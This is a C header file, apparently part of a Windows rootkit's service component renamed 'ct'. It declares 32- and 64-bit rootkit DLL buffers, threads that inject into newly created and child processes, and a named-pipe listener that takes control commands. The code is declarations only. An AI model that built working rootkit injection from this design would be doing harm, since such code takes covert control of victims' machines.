#include "ctmindef.h"
#include "ReflectiveDllMain.h"

/// <summary>
/// The 32-bit ct DLL.
/// </summary>
LPBYTE RootkitDll32;
/// <summary>
/// The size of the 32-bit ct DLL.
/// </summary>
DWORD RootkitDll32Size;
/// <summary>
/// The 64-bit ct DLL.
/// </summary>
LPBYTE RootkitDll64;
/// <summary>
/// The size of the 64-bit ct DLL.
/// </summary>
DWORD RootkitDll64Size;

/// <summary>
/// The thread that listens for notifications about created child processes.
/// </summary>
HANDLE ChildProcessListenerThread;
/// <summary>
/// The thread that checks for new processes every 100 ms.
/// </summary>
HANDLE NewProcessListenerThread;
/// <summary>
/// The thread that listens for commands on the control pipe.
/// </summary>
HANDLE ControlPipeListenerThread;
/// <summary>
/// Specifies whether to temporarily pause injection.
/// <para>This flag is related to the CONTROL_CT_PAUSE_INJECTION control code.</para>
/// </summary>
BOOL IsInjectionPaused;

BOOL WINAPI DllMain(_In_ HINSTANCE module, _In_ DWORD reason, _In_ LPVOID reserved);

/// <summary>
/// Initializes the ct service and writes the ct header.
/// </summary>
/// <returns>
/// TRUE, if the ct service was successfully loaded;
/// otherwise, FALSE.
/// </returns>
BOOL InitializeService();
/// <summary>
/// Detaches the ct service cfrom this process.
/// </summary>
VOID UninitializeService();
/// <summary>
/// A function that can be invoked using NtCreateThreadEx to detach the ct service from this process.
/// <para>The address of this function is written to the ct header.</para>
/// </summary>
static VOID DetachService();

/// <summary>
/// Callback for newly created child processes that should be injected.
/// </summary>
/// <param name="processId">The process ID of the new process.</param>
VOID ChildProcessCallback(DWORD processId);
/// <summary>
/// Callback for new processes that should be injected.
/// </summary>
/// <param name="processId">The process ID of the new process.</param>
VOID NewProcessCallback(DWORD processId);
/// <summary>
/// Callback for commands sent to the ct service.
/// </summary>
/// <param name="controlCode">The control code of the command.</param>
/// <param name="pipe">A handle to the named pipe that contains data about the command.</param>
VOID ControlCallback(DWORD controlCode, HANDLE pipe);